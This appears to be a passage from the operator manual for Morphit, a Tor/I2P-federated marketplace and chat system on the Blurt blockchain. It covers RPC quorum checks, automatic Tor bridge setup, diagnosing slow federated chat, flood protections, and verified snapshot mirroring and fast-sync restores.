> **Trust reminder:** reaching a node over Tor/I2P hides *where* you read, not *whether* the data is true. The indexer reads each block from one RPC endpoint and trusts its content; a periodic quorum check (one sampled block every five minutes, logged as `chain_consistency_disagreement`) is an alarm, not a filter. Since v1.20.0 two things no single endpoint can fake are enforced: the head tailer shows a chat message, review notification or order cancel live only if its signature recovers to the signer's posting key, and a posting-key rotation read from a block is stored UNCONFIRMED until RPC operators agree on it. A key or snapshot is confirmed only when at least two operator names agree, they are a strict majority of those that answered, and no other answer could be newer (a stale answer never wins); any other disagreement delays the confirmation and asks again (up to 5 operators per read), and a lone dissent is overruled only after it has stood alone on 3 reads over at least 10 minutes. Reads of a block by height outvote a lone dissenter at once. Operators are counted by the names in the node list; the default hidden-network nodes are run by the project, so on a hidden-only node this agreement is not between independent parties. Keep your RPC list to operators you trust; `chain_consistency_disagreement` in the log means one of them served a different chain.
>
> **Chat blocks are confirmed by two operators (v1.21.14).** The durable chat handlers store an op as written by the account it names; they do not check signatures. So a block that carries any chat or inbox op — `morphit_chat_v1`, `morphit_chat_read_v1`, `morphit_chat_folders_v1`, `morphit_chat_identity_v1`, `morphit_stranger_fee_v1`, `morphit_block_v1` — is applied only when two RPC operators (by node name) serve the same transaction, signatures included, at each such position (`apps/indexer/src/indexer/fee/btcFeeBlockConfirm.ts`, the check that already covered BTC-fee orders and the official ops). Until two agree the block is retried, not applied, and the stall is logged as an error every 5 failed attempts (`BlockNotConfirmedError`) — except a block whose only such ops are chat and inbox ops: when no two operators have agreed for 10 minutes (`CHAT_QUORUM_WAIT_MS`, one wait per outage, not per block), such blocks are applied on the serving operator's word, each logged as `chat_block_single_source_after_wait`, and the pool is asked again once a minute until two agree. The second operator's copy of each chat block is fetched ahead, eight at a time, so a node catching up is not held to one block per round trip. **A pool with only one operator configured has nothing to compare with and applies such blocks on that operator's word**, logged. A hidden-only node whose pool is only the default hidden nodes is, as above, comparing nodes run by one project.

---

### `morphit-ops doctor` checks the batch size on a privacy-only instance too

The batch-size check sends an 8 KB batch-shaped body to your own public origin and reports whether it got through. On a privacy-only instance that always failed — the box cannot resolve its own `.onion` from itself — so the check ended "could not verify" for exactly the operators who depend on federated chat most.

It now falls back to the **hidden-service front end**: `127.0.0.1:8090`, where `HiddenServicePort 80` and the i2pd tunnel deliver. That is not the loopback shortcut this check otherwise warns against — the front end *is* the proxy, so the request crosses the same server block, the same location match and the same `client_max_body_size` a real peer's push does. Set `MORPHIT_ONION_FRONTEND_PORT` if yours listens elsewhere.

The fallback runs only when the public origin is unreachable. A clearnet instance whose proxy refuses batches still fails the check, as it must.

## 51.0. When your network filters Tor: bridges, set up for you

Some networks block Tor: they send `torproject.org` names to a sinkhole and let connections to Tor relays open but starve the circuits built over them. Tor on such a server loads nothing, its `.onion` cannot publish its descriptor, and nobody can reach it over Tor (morphitir, 2026-10-09: `bridges.torproject.org` resolved to `10.10.34.36`; plain Tor loaded 0 of 6 pages). Over Tor **bridges** — Snowflake and obfs4, which disguise Tor's traffic — the same server worked at once.

`morphit-ops upgrade` handles this in its background checks, and `morphit-tor-bridges.timer` runs the same check between upgrades (half an hour after the timer starts — at boot, or when an upgrade turns it on — then every 6 hours; one run at a time, at most 45 minutes each). To run it now: `sudo morphit-ops upgrade --tor-bridges`.

1. If Tor is running and loads **nothing** — neither this server's `.onion` nor a page through it, a few tries over up to four minutes — the Tor bridges repair starts. A Tor that works without bridges is never touched; one that works over bridges only as in step 6.
2. It installs the transport programs from your distribution (`snowflake-client`, `obfs4proxy`; Tor's own AppArmor profile already allows both). A Tor/I2P-only server uses **obfs4 only**: Snowflake asks DNS for its front and its STUN servers, and that server's egress rule refuses DNS to every user. Its package downloads go through Tor, so `obfs4proxy` is installed there while Tor still works (every check does it when it is missing). If its Tor already loads nothing, bring it in by hand: on a computer that can reach your distribution, `apt-get download obfs4proxy`; copy the `.deb` file to the server; there, `sudo apt-get install ./obfs4proxy_*.deb`, then `sudo morphit-ops upgrade --tor-bridges`.
3. It writes the bridges into `/etc/tor/torrc` between `# >>> morphit: Tor bridges` markers, only after `tor --verify-config` accepts the file. The first original is kept as `/etc/tor/torrc.bak-before-bridges`; the onion service's keys are not touched.
4. Tor restarts and must connect (up to five minutes), then this server's `.onion` (or a page) must load through it.
5. A server already on bridges that loads nothing gets this release's bridges again; if that fails too, it tries plain Tor, and when plain Tor works the bridges come out of `/etc/tor/torrc` (a network that stopped filtering Tor).
6. A server on bridges that works is checked, at most once a day, with a separate, throwaway Tor client without bridges (its own empty config and data directory, run as Tor's own user; the server's Tor is not touched). That client connects to public Tor relays, which a filtering network can see. When it loads through plain Tor, the bridges come out, proven as in step 4. If this server's Tor then does not work without them, they go back, Tor is proven to work over them again, and plain Tor is not tried for a week.
7. When nothing works, the `torrc` the run found is put back and Tor restarted on it. If the file cannot be written back, the result says so and names `/etc/tor/torrc.bak-before-bridges`.
8. `/etc/tor/torrc` is read again before each write: an edit made during the check (by you, Ansible or another repair; the onion proof-of-work repair does the same) is never overwritten or put back over; the check stops and the next one looks again.

Each Snowflake bridge is written with one domain front as `front=` (the first of its `fronts=`): Ubuntu's `snowflake-client` reads only that form. The timer runs only with a `morphit-ops` that knows `--tor-bridges` (`ExecCondition=`), so on a server moved back to an older release it does nothing.

**Where the bridges come from.** A filtered network blocks `torproject.org` too, so the release carries the list Tor Browser ships: `ops/tor/builtin-bridges.json`, fetched from `https://bridges.torproject.org/moat/circumvention/builtin`. To refresh it (on a machine that can reach that address): `curl -fsS -X POST -H 'Content-Type: application/vnd.api+json' https://bridges.torproject.org/moat/circumvention/builtin`, and put the answer under `"bridges"` in that file.

**Before the bridges: a Tor the network still accepts.** Since 28 October 2026 the Tor network refuses Tor older than 0.4.9 (it stops at "Bootstrapped 30%" and loads nothing, with or without bridges). Ubuntu 24.04 shipped 0.4.8.10 and published 0.4.9.11 in noble-updates, which Ubuntu's automatic updates do not install. So the upgrade, and the same timer before each bridges check, first install Ubuntu's Tor 0.4.9 when `tor --version` is older (keeping `/etc/tor/torrc`), then check that a hidden Blurt node answers through it (`apps/ops-cli/src/lib/torVersionHeal.ts`). On a zero-clearnet server apt goes through Tor, which works only while the old Tor still connects; once it does not, nothing is tried and the upgrade says how to bring Ubuntu's `tor` and `tor-geoipdb` 0.4.9 packages on a USB stick and install them with `sudo apt install ./tor_*.deb ./tor-geoipdb_*.deb`. Ansible upgrades an older Tor too.

**Checking it.** `grep -A3 'morphit: Tor bridges' /etc/tor/torrc` shows the block; `sudo journalctl -u tor@default -n 50` shows Tor connecting ("Bootstrapped 100%"). The IPFS seed check after an upgrade now tries the `.onion` three times and, when it still fails, prints curl's own reason and points here.

## 51.1. Diagnosing federated chat when it is slow

Federated chat is supposed to land in under six seconds between any two instances. When it does not, the question is almost always *which* of the two possible failures you have, and they look identical from the outside:

- **the message went over the chain instead**, because the direct push to the recipient's instance did not land, or
- **the push landed, slowly**, because the transport is slow.

`/v1/health` separates them, under `fastpath.federation` (counters) and `fastpath.federationDiagnostics` (reasons). Both are **operator-only**: the whole `fastpath` block appears only on the operator-local path, which `morphit-ops` uses and the public edge strips, so read it with the ops CLI or by hitting the indexer directly rather than through your own front door.

**Verifying the safety rule yourself.** The fast path must never write message state to the database — that is what makes displaying an unconfirmed message safe. Its only writes are the notification queues `push_pending` and `offline_notify_pending`. On a box with a database you can check it rather than take it on trust:

```bash
# Run on: the machine with the indexer's database (a dev box or a node you can point at a SCRATCH database).
cd /opt/morphit/apps/indexer
TEST_DATABASE_URL="postgres://USER:PASS@localhost:5432/SCRATCH_DB" npm run test:integration
```

Use a scratch database, not your live one — the suite creates and drops its own schemas. `fastpath-writes-nothing` photographs every table, pushes a real signed message through the real intake, and fails if any row changed outside those two queues (and checks that a notifiable message adds exactly one `push_pending` row, plus one `offline_notify_pending` row when the recipient has a confirmed offline-notice address). Without `TEST_DATABASE_URL` the suite skips, which is why it does not run as part of the ordinary battery.

**`morphit-ops health` is the short way, and it does the interpreting for you.** Under the indexer block it prints a `Fed. chat:` line and, when there is anything to say, the reason underneath it:

```
      Fed. chat:     degraded — tor unusable from this box (12 delivered, 40 failed)
            ↳ your tor is not answering — start it; the next warm-up clears this
            ↳ 3/3 routes warm
            ↳ received 3 from peers
```

That is the case worth recognising: **40 failures that are not the federation's fault.** A count like that reads as a problem with your peers, and the second line is the answer — one daemon on your own machine. The same block names the corroboration state described below, so a Lokinet fault that has not been convicted shows as "1 unexplained loki fault" rather than as an empty `networksDown` beside failures that say `localFault: true`.

An indexer older than v1.18.0 has no federation block, and the line is omitted entirely rather than printed as zeros — during an upgrade that distinction matters, because "0 delivered" would read as a fault rather than as a version difference. The raw fields below are still there for anything the summary does not cover.

| field | where | what it tells you |
| --- | --- | --- |
| `peerDeliveries` | `federation` | pushes that a peer accepted |
| `peerFailures` | `federation` | pushes that did not land at all |
| `networksDown` | `federation` | how many hidden networks **this box** currently cannot use |
| `lastWarmOk` / `lastWarmTotal` | `federation` | how many peer routes the last background warm-up brought up |
| `networksDown` | `federationDiagnostics` | **which** ones, by name |
| `recentFailures` | `federationDiagnostics` | the last 20 failures: peer origin, reason, and `localFault` — true when the push never left your machine |
| `networksSuspected` | `federationDiagnostics` | local faults recorded against a network that has **not** been taken off the list, by name and count — see the Lokinet note below |
| `verified` / `shed` | `federationIntake` | pushes from peers that were checked and displayed, and pushes declined because the queue was already as deep as this box can clear in time |
| `admissionDepth` / `verifyCostMs` | `federationIntake` | how many pushes this box will queue before declining, and the measured time each one holds the queue (its signature check and what runs before the next) — see below |
| `replayTableFull` / `replayQuota` | `federationIntake` | pushes declined to protect the replay memory: because the whole memory was full, or because one account already holds its share of it (250 entries). Non-zero `replayQuota` is one account pushing far faster than anyone types — see "When someone floods fast chat" below |
| `refusedLocally` / `dispatchedAfterChain` | `federation` | chat sends this instance would not pass to peers because they were malformed, oversized or mixed with other operations; and sends it could not verify itself, so it held them until the Blurt node accepted them |

### When your instance declines pushes: `intake queue held to N`

Every message a peer hands you has its signature checked before it is shown, and
those checks run one at a time. So anything queued is waiting behind all the
checks ahead of it — the length of the queue is really a length of *time*, and
how much time depends on how fast your hardware is.

Since v1.18.0 your instance measures its own checks and queues only as deep as
it can still clear inside six seconds. Since v1.24.9 the measurement includes
the time the rest of the instance runs between checks, and the bound keeps a
margin of half again, because the measurement is an average and a busy box runs
over it. When that bound is below the maximum,
`morphit-ops health` says so:

```
      Fed. chat:     3 peer(s) (120 delivered, 8 failed)
            ↳ received 97 from peers, 61 shed
            ↳ intake queue held to 168 (18.2ms per check) so pushes still land inside 6s — extra pushes go by chain
```

**This is the design working, not a fault.** A declined push is carried by the
blockchain exactly as every chat message was before this release — it arrives,
just at chain speed. The alternative, which is what earlier builds did, is to
accept the message, tell the sending instance you have it, and deliver it
outside the six seconds; that is worse, because nobody is told.

What to do about it, in order of how much it helps:

- **Nothing, if `shed` is small or occasional.** A burst during a busy minute is
  what the mechanism is for.
- **Look at `verifyCostMs`.** Each check is a signature recovery plus one
  `SELECT` against `accounts`. A figure well above ~6 ms usually means the
  database round trip is slow — Postgres on a contended disk, or a container
  boundary between the indexer and the database. §30 and §33 cover both.
- **Give the box more CPU, or a quieter one.** The check is CPU-bound and the
  worker is single-threaded by design (it must not starve the SSE streams that
  deliver the messages).

A sustained `shed` with `admissionDepth` at its floor means this instance cannot
keep the six-second promise at all and effectively everything is going by chain.
That is worth acting on; the fast path is still working, it is simply not fast
enough on this hardware to be worth much.

### When someone floods fast chat

Anyone can post to `/v1/federation/chat-fast` and `/v1/broadcast`. Since the
v1.18.0 deep review, your instance protects the fast path like this:

- **It only forwards what a peer would accept.** A chat message sent through
  your instance goes to your peers only if it is a single, well-formed chat
  operation of normal size whose signature checks out against your own copy of
  the sender's key. If your instance cannot check it (a brand-new account, a key
  it has not confirmed yet), it waits until the Blurt node accepts the message,
  then forwards it. A message the node refuses is never forwarded. The counters
  are `refusedLocally` and `dispatchedAfterChain`.
- **No single account can fill the replay memory.** Each account can hold at
  most 250 entries of it at once. That is far more than any person sends in the
  eight minutes an entry is kept, so one account flooding its own messages only
  gets its own extra messages declined (`replayQuota`). Everyone else keeps
  fast delivery.
- **A full intake queue drops the flooder's messages first.** When the queue is
  full, your instance drops a message from whoever holds the most of the queue,
  or from a name whose messages recently failed their signature check. It no
  longer drops the newest arrival. One busy or hostile sender cannot push
  everyone else onto chain speed.
- **Chain look-ups have two separate budgets.** A message whose signature does
  not match the key on file can only use up the budget for mismatches. A sender
  your instance simply has not confirmed yet, which is everyone for the first
  minutes after an upgrade, draws from a separate budget. Junk cannot use that
  one up.

**What it cannot fully prevent** (a known limit, not a fault): someone can post
junk that *claims* to come from a real account without holding its key.
Nothing can tell that junk from the real thing before its signature is
checked, and over Tor every caller comes from the same address, so the sender
cannot be rate-limited. The protections above limit the damage to **the
account whose name is being used**. That account's own messages may lose fast
delivery while the flood lasts. Other senders are not affected. An attacker
who uses many different names at once, one message each, can still fill the
queue. Your instance then declines pushes as described above, and every
message still arrives by chain at chain speed. Nothing is lost and nothing
false is shown. A sustained, rising `shed` with `refused` climbing alongside
it is what this looks like in `/v1/health`.

**Start with `networksDown`.** If it is non-empty, the problem is on your machine, not in the federation: your Tor, i2pd or lokinet is not answering. The warm-up loop also names them in the log line `peer_routes_warmed` (`networks_down: ["tor"]`). Start the daemon; the next warm pass clears the mark, and so does the first push that succeeds.

`localFault: true` on a recent failure says the same thing per push: the peer was never asked. A peer that genuinely refused carries an HTTP `status` instead.

Chat fan-out uses Tor only (see "How fast chat reaches other instances" in §51), so with your Tor down no push lands anywhere: a peer's `https://` origin is reached through a Tor exit too. Those messages still arrive, through each receiving instance's head tailer, at chain speed (a few seconds), and through the durable poller in any case. I2P and Lokinet being down does not affect fan-out; it affects probes and price sampling. (Before the 2026-10 transport change a peer that also published a clearnet origin was dialled there directly when a hidden network was down. That fallback no longer exists.)

**Lokinet is named more slowly than the other two, on purpose.** Your instance
decides a network is its own fault from the shape of the failure. Tor and I2P
say so plainly — the failure names your own proxy, and no peer can produce that
shape. A Lokinet failure is a name that would not resolve, and a peer whose
published `.loki` address is stale or mistyped fails in precisely the way your
own router being stopped fails. There is nothing in the error to tell them
apart.

So on Lokinet your instance waits until **two different peers** have failed
before it names the network. A router that is actually stopped supplies the
second immediately, because it fails every address it is given, so a real outage
still shows up in the same batch. (Until the final v1.18.0 review this counted
two different *addresses*, and one registration could publish two: a single
peer with two dead names could take a network away from everyone. It now takes
two separate instances to agree.) What this avoids is one peer's out-of-date
chain record taking the network away from every other `.loki` peer — and
silently moving their traffic to your clearnet origin, if you publish one.

The practical consequence when reading `/v1/health`: if you have exactly ONE
`.loki` peer in your directory and your router is stopped, `networksDown` will
not name Lokinet, because one peer can never be corroborated. That is what
`networksSuspected` is for — it shows `{"loki": 1}`, meaning "one local fault
recorded, not enough to convict". **`networksSuspected` holding steady at 1 while
messages keep failing is the signature of this case**, and the answer is to check
`lokinet status` on the box rather than to wait for `networksDown` to populate,
because with one peer it never will. A count of 2 or more means the network has
already been marked down and will appear in `networksDown` instead.

**If `networksDown` is empty and `peerFailures` is climbing**, the failures are the peers'. `recentFailures` distinguishes a refused size (`HTTP 413`, fixable — see the federation `client_max_body_size` note in §22) from a peer that is simply unreachable.

### Measuring real fast-chat latency to a peer: `ops/fastchat-latency-probe.sh`

The six-second figures in the release notes were measured in software, with the hop times of Tor and I2P modelled. This script measures your actual circuits. It times GETs of the peer's public `/v1/health`, which is the request the warm-up makes. It sends no chat and changes nothing on either box.

Run it **on the sending instance**, pointed at the **other** instance's `.onion` or `.b32.i2p` address. Then run it on the other box, pointed back: circuits are not symmetric, and the slow direction is the one users notice.

```
bash /opt/morphit/ops/fastchat-latency-probe.sh http://<peer>.onion
bash /opt/morphit/ops/fastchat-latency-probe.sh http://<peer>.b32.i2p --samples 20
```

What it does, and why each part matters:

- **Same path as the indexer.** Tor goes through the SOCKS port. I2P goes as a `CONNECT` tunnel through the router's HTTP proxy, the way the indexer dials it, so a router that refuses tunnels shows up as a failure rather than a timing.
- **Only real answers count.** A sample counts only when the peer answered with an HTTP status from 200 to 499. An error page from your own proxy used to count as a fast round trip and produced `PASS`.
- **Each cold sample gets its own Tor circuit,** by asking Tor for stream isolation. Without that, all three could ride one existing circuit and the "no warm-up" figure came out too low.
- **Your indexer's own settings.** It reads `MORPHIT_INDEXER_TOR_SOCKS` and `MORPHIT_INDEXER_I2P_HTTP_PROXY` from the environment, then from `/etc/morphit/indexer.env` and `/opt/morphit/morphit.env`. A value written with a scheme (`http://127.0.0.1:4444`) is accepted. A setting that is present but **blank** means that network is off, as it does for the indexer, and the probe says so instead of trying the standard port.
- **A bare address only.** The peer must be a scheme, a host and an optional port, such as `http://<peer>.onion`. Anything with a path, query, fragment or user name is refused. The network used to be decided by how the text ended, so `http://example.com?.loki` counted as Lokinet and was fetched directly.
- **No clearnet.** Given a clearnet address it refuses, unless you add `--allow-clearnet`. It used to connect directly from your server's own address, which on a tor-only box is the thing the box exists not to do.

It prints the cold samples, then the warm ones on a single reused connection, then an estimate for a message whose three legs are all hidden (browser → instance → instance → browser):

| Verdict | Exit | Meaning |
| --- | --- | --- |
| `PASS` | 0 | Even the slowest round trip seen fits the six seconds. |
| `MOSTLY WITHIN` | 0 | Typical delivery fits, the slowest round trip seen did not. Suggestions for this box follow. |
| `SLOWER THAN THE TARGET` | 1 | Messages arrive, but take longer than six seconds on this route. Suggestions follow. |
| "could not be reached" | 1 | No sample got an answer from the peer. Check the daemon named in the output, and the peer's current address. |

The estimate assumes three hidden legs. A user who reaches their own instance over the clearnet does not pay one of them, so for that user the real figure is lower.

**Peers' idle connections now last five minutes.** The frontend nginx that every Tor and I2P visitor reaches sets `keepalive_timeout 300s 300s`. Before the final v1.18.0 review it used nginx's default of 75 seconds. Other instances renew their warmed connection to you every three minutes, so it was always closed by then, and each renewal paid for a new tunnel. `morphit-ops upgrade` refreshes the frontend config and restarts the container. (Chat pushes no longer ride these connections: since the 2026-10 transport change each push builds its own Tor circuit. The three-minute visits to peers' onions still run; they let Tor keep each peer's onion descriptor and show a dead local Tor early.)

## 52. Fast-sync and the federation snapshot mirror

A brand-new indexer starts with an empty database. Deriving it honestly means replaying millions of blocks over RPC, which takes days — and considerably longer over Tor or I2P. **Fast-sync** skips that: the node restores a ready-made copy of a synced database and replays only the short gap since the copy was taken. It is on by default, and it is the difference between a new instance being useful in minutes and being useful next week.

Fast-sync depends on exactly one artifact: a small indexer snapshot (about 600 kB today) that `@morphit` anchors on-chain via a signed `indexer_snapshot_v1` operation. This section is about how that artifact gets made, how it stays reachable, and what your box does about it.

### One signer, many mirrors

Only the canonical instance **generates and anchors** the snapshot. Its daily job exports its own indexer DB and pins the tarball; it does **not** put it on the chain. That is a step on the publisher's laptop, which holds the `@morphit` posting key: it broadcasts the CID and SHA-256 on-chain under one signature. (The job broadcasts by itself only when a key file `/etc/morphit/snapshot-signing.wif` exists on the server, and then warns that the key does not belong there.) That means there is exactly one trust decision in the whole system, and no operator ever has to judge whose database view to accept.

Every other instance **mirrors** it: pins that same CID to its own Kubo node and re-serves the bytes. Serving costs nothing extra — your frontend already proxies `/ipfs/` to the local gateway, so a pinned snapshot is immediately reachable over your clearnet origin, your `.onion` and your `.b32.i2p` alike, with no new routes and no new ports.

Mirroring is **not** a trust claim. A newcomer proves every downloaded byte against the SHA-256 that `@morphit` signed, so a broken or hostile mirror is caught by arithmetic rather than by reputation. That is precisely why the whole federation can mirror without anyone being vetted — and why losing any single box, including the canonical one, no longer stops new instances from coming online.

### Why this matters for Tor/I2P-only nodes

Before mirroring existed, a newcomer could fetch the snapshot from the canonical box's HTTPS mirror or a handful of public clearnet IPFS gateways. A zero-clearnet node can reach none of those. The result was backwards: the nodes whose privacy posture we most want to encourage were the only ones condemned to a multi-day replay.

With mirrors in place, a hidden-only newcomer fetches from a peer's `.onion` or `.b32.i2p` over the transport it already speaks, and **never opens a clearnet socket to do it**. Since v1.21.5 the signed snapshot record itself names the publisher's own `.onion` and `.b32.i2p` (`hidden_mirrors`, written by `ops/pin-indexer-snapshot.sh` from what the publisher's indexer advertises at `/v1/instance`), so a newcomer — which has no indexer and so no federation directory yet — learns a private source from the record it already verifies. Before that it looked only for operator registrations in `@morphit`'s history, which holds none, and always fell back to a replay. If no private address is known, fast-sync refuses and falls back to a full replay rather than quietly reaching for a clearnet gateway — finishing faster is not worth deanonymising the box.

### What runs on your instance

| Job | Who runs it | When |
| --- | --- | --- |
| `morphit-snapshot-mirror.timer` → `ops/snapshot-mirror.sh` | every instance with IPFS hosting | weekly (a calendar timer at a fixed per-server time in the week; a run missed while the server was off happens at its next start), and on every `morphit-ops upgrade` |
| `morphit-snapshot-publish.timer` → `ops/snapshot-autopublish.sh` | canonical publisher only (`morphit_snapshot_publisher: true`) | daily: exports and pins a new snapshot when the indexer is caught up. It does not anchor it on chain: that is a manual step on your laptop (below) |

The mirror job:

1. reads the newest signed `indexer_snapshot_v1` op from chain, over whatever transport your node already uses (hidden RPC included — no clearnet required). Since v1.18.0 it only accepts an op that **two RPC operators agree on** (a node's `.onion` and `.b32.i2p` count as one operator; the default hidden nodes are all run by the project, so on a hidden-only node the signature is the real check) and whose signature comes from the pinned `MORPHIT_INDEXER_OFFICIAL_POSTING_PUBKEY` — the same key the release and RPC-directory checks use. If the nodes it can reach do not agree yet, it pins nothing and tries again next run;
2. refuses outright if the snapshot is for a different chain;
3. pins the CID to your Kubo. When Kubo's own swarm cannot fetch it — a Tor/I2P-only box often has only two or three swarm peers, so with fewer than five the swarm gets 3 minutes — it asks the federation peers' `.onion` and `.b32.i2p` addresses (the publisher's own from the signed record first, then this node's federation directory with the publisher's instance leading, then any registration in the history it read), and then the hidden Blurt RPC nodes in its settings (since v1.21.7; those running hidden-rpc v1.3.0 or later serve it; for other RPC software see [HIDDEN-RPC-SNAPSHOT-MIRROR.md](HIDDEN-RPC-SNAPSHOT-MIRROR.md)), for the snapshot as a CAR (`/ipfs/<cid>?format=car`; up to 64 MB, no redirects) and imports that, pinning only the anchored CID, whatever roots the CAR names. Fetching stops 18 minutes into the run, which leaves the steps after it the time they may take within the run's 30 minutes;
4. reads the pinned content back and **verifies it against the on-chain SHA-256** — if it does not match, the pin is removed and your box serves nothing rather than serving something a newcomer will reject;
5. unpins the snapshot it was serving before and runs a repo GC. One live snapshot per box, never a growing pile — nobody wants last month's copy when this month's exists.

Every step is best-effort. A box that cannot mirror right now is not a broken box; it just is not helping yet, and it retries on its next run.

**Why weekly rather than monthly:** a mirror must not lag the publisher. A newcomer looks up the *newest* anchored CID, so a mirror that last refreshed a month ago may hold a CID nobody is asking for. Weekly keeps mirrors in step for roughly 600 kB, and the job is a cheap no-op when nothing has changed. When this box already holds the newest anchored snapshot, the run says how old that snapshot is. On the box that publishes the snapshot (it has `/etc/morphit/snapshot-publish.env`), once the anchored one is more than two days old, the run also says how many newer exports wait here to be anchored and prints the exact commands to anchor the newest one on your laptop. It is a calendar timer (`OnCalendar=weekly`, `Persistent=true`): systemd keeps `Persistent=` only for calendar timers, so the earlier `OnUnitActiveSec=7d` timer kept no record of its last run (on morphit.io, `systemctl list-timers` on 29 October showed its last run on 25 September and the next one due on 5 November). `RandomizedDelaySec=6d` with `FixedRandomDelay=true` spreads the federation over the week, each server at its own steady time.

### Turning it off, and turning publishing on

Mirroring rides on IPFS release hosting. A box without Kubo skips it silently; to opt out entirely, disable the timer:

```
sudo systemctl disable --now morphit-snapshot-mirror.timer
```

Publishing is **off by default** and should stay that way. An ordinary instance must never start anchoring snapshots under its own account just because it was installed with defaults. Exactly one instance in the federation publishes; set `morphit_snapshot_publisher: true` only on that box.

### Checking it

```
systemctl list-timers 'morphit-snapshot-*'
sudo systemctl start morphit-snapshot-mirror.service   # run it now
journalctl -u morphit-snapshot-mirror.service -n 50
cat /var/lib/morphit-ops/snapshot-mirror.json          # which snapshot you serve
```

A healthy run ends with a line confirming the SHA-256 matched and that this instance now mirrors the federation snapshot. If it reports that no snapshot has been anchored yet, there is nothing to mirror and nothing to fix.

### Fast-syncing a new node

On a fresh box the install wizard offers fast-sync by default; `morphit-ops fast-sync` runs it at any time. It picks sources in this order (v1.21.7): your own gateway if you run one (it serves only what it already holds), then federation peers over Tor and I2P (the publisher's own addresses from the signed record first), then — on a node in the public IPFS network, never a Tor/I2P-only one — your own IPFS node asking the network for it, then the hidden Blurt RPC nodes in your settings (those running hidden-rpc v1.3.0 or later serve it, and what operators of other RPC software can run is in [HIDDEN-RPC-SNAPSHOT-MIRROR.md](HIDDEN-RPC-SNAPSHOT-MIRROR.md)), then the signed HTTPS mirror, then public IPFS gateways — with the clearnet tiers omitted entirely on a hidden-only node. A hidden source is never allowed to redirect the download. Whatever answers first is verified against the on-chain record before anything is restored, so which mirror served you affects only your wait, never your safety.

**What every downloaded copy must pass before it is unpacked (v1.21.7).** It must be exactly the size the signed record gives (a longer download is cut off there); the archive is read by fast-sync itself, not by `tar`, and only `manifest.json` and `indexer.sql.gz`, as plain files of bounded size, are accepted; the dump inside must match the signed SHA-256. A copy that fails any of these is thrown away and the next source is tried — one bad source can no longer stop the run or fill the disk.

**What `sudo morphit-ops fast-sync` does, in order.** Run it on your server.

1. It reads what your indexer's database holds now. If the database does not answer, it says so and stops; nothing is stopped or changed.
2. It finds the snapshot it would restore and tells you its block and how old it is, from the chain's own clock, and how many blocks your indexer then catches up by itself. A snapshot more than two days old gets a warning: new snapshots are anchored on the chain by hand, not on a schedule, so there may be no newer one yet. Nothing is downloaded for this. (With `--from-file`, it shows the file's block and when it was exported instead.)
3. If your node already has its own indexer data, it shows your block next to the snapshot's, lists what only this node holds and a restore would lose (queued relay payouts, push subscriptions, offline-notice addresses, your moderation clearances and local blocks, view counts and price observations), and asks **Replace this node's database with the snapshot?** The default is **No**, which changes nothing. `--force` skips this question.
4. It asks you to type `fast-sync` to go on. Anything else changes nothing.
5. Only then does it stop the relay and the indexer (those that are running), restore, and start them again: the indexer first, and the relay once the indexer answers on the restored database. If the indexer does not answer in time, the relay is left stopped, and fast-sync prints the command to start it once `sudo morphit-ops health` shows the indexer answering.

If you press Ctrl+C while the services are being stopped, nothing is restored and the services that were stopped are started again. A Ctrl+C during the restore goes to the restore itself. Stopped before it starts writing the database, the database stays as it was and the services are started again; stopped later, it can end as the next paragraph describes.

**If the restore went through but its checks did not (v1.21.7).** When the op-log spot-check quarantines the restored database, its clean-up fails, or the run is stopped (Ctrl+C) after the restore began writing, fast-sync exits with code 4 and leaves the indexer **stopped** (and the relay, if it stopped it): the database was replaced, and must not be served. It then prints the two ways on, with the commands for your server:

1. Restore a fresh copy (its checks run again, on a new sample). On your server:

   ```
   sudo morphit-ops fast-sync
   ```

2. If the snapshot fails its checks again, rebuild the indexer's database from the chain instead (§46, "The reset"). Nothing permanent is lost, because every order and review is on the chain, but replaying it is slow. Please also tell the Morphit maintainers that the snapshot failed its checks.

**What fast-sync checks before it restores anything (v1.18.0).**

- **Which snapshot.** The newest `indexer_snapshot_v1` op is read from at least two RPC operators, and they must agree on it and on the block that holds it; a stale answer never wins, and a lone dissent delays the choice (operators are counted by the names in the node list; the default hidden-network nodes are run by the project, so on a hidden-only node this agreement is not between independent parties). Its signature must come from the pinned `@morphit` posting key (`MORPHIT_INDEXER_OFFICIAL_POSTING_PUBKEY`). One misbehaving RPC node can no longer choose your snapshot. With `--signer <account>` for any other publisher, you must also pass `--signer-pubkey <BLT…>`, the key you trust for that account.
- **What is in it.** A snapshot is data only. The restore refuses a snapshot that defines any function, trigger, rule or `DO` block ("creates code … a snapshot is data"), and refuses any psql command (`\…`) in the dump, and psql runs in its restricted mode, so it refuses one anywhere in a line as well. The restore runs as **one transaction**: if anything fails, your existing database is exactly as it was. Ownership and privilege statements are left out, so the restore works whatever your database role is called.
- **psql version.** That restricted mode needs a PostgreSQL client from August 2025 or later (13.22, 14.19, 15.14, 16.10, 17.6, or any 18). With an older `psql`, fast-sync stops before it changes anything and asks you to update the `postgresql-client` package.
- **Stop the relay too.** Before a manual restore, stop `morphit-relay` as well as `morphit-indexer`, and start the relay only after the indexer has started once: the indexer's start-up check removes any database code Morphit does not create and holds unsent relay payouts. If it logs `foreign_database_code_removed`, review the held payouts in `sudo morphit-ops` (failed broadcasts) and re-queue only the genuine ones.
- **Your own state stays yours.** Snapshots carry only what the chain proves. The publisher's push subscriptions, push queue, relay payout queue, view counters, price observations, moderation clearances and local operator blocks are never exported. If an older snapshot still contains them, they are removed on restore.
- **The op-log spot-check.** After the restore, the spot-check compares a random sample of the restored ops, orders and accounts against the chain. A pass lowers the odds that the snapshot holds made-up data; it does not rule it out. `snapshot-verify-oplog.ts` exits `0` when verified, `3` for QUARANTINE (a sampled op is not on the chain as recorded) and `2` when inconclusive (chain unreachable, nothing to sample, or fewer than 80% of the sample could be checked). Only `3` means quarantine. A crash counts as inconclusive, never as a verdict.
- **The RPC directory in a restored database.** The indexer re-checks it against the chain on start. The directory op must be in the recorded block, agreed by two RPC operators and signed by the pinned key. Only the endpoints in that signed op join your RPC pool. A stored directory the chain does not back is deleted. Until the check can reach the chain, the built-in endpoint list carries the node.

### Publishing: the first snapshot, and automating it afterwards

There is no bootstrap path for the **very first** snapshot on a new federation —
nothing is anchored, so there is nothing for a mirror to find. It is a one-time
manual sequence on the canonical box:

```
sudo touch /etc/morphit/snapshot-publish.env        # opt in (empty is fine)
sudo systemctl enable --now morphit-snapshot-publish.timer
sudo systemctl start morphit-snapshot-publish.service
```

The job exports, pins, announces and writes a payload, then stops and prints the
exact commands, with this server's name and the payload's path filled in. Run
them on your laptop, in your Morphit folder (the machine that holds the
publisher's key): one copies the payload down with `scp -O root@<server>:…`
(the payload sits inside the IPFS repo; the `morphit` service user has no
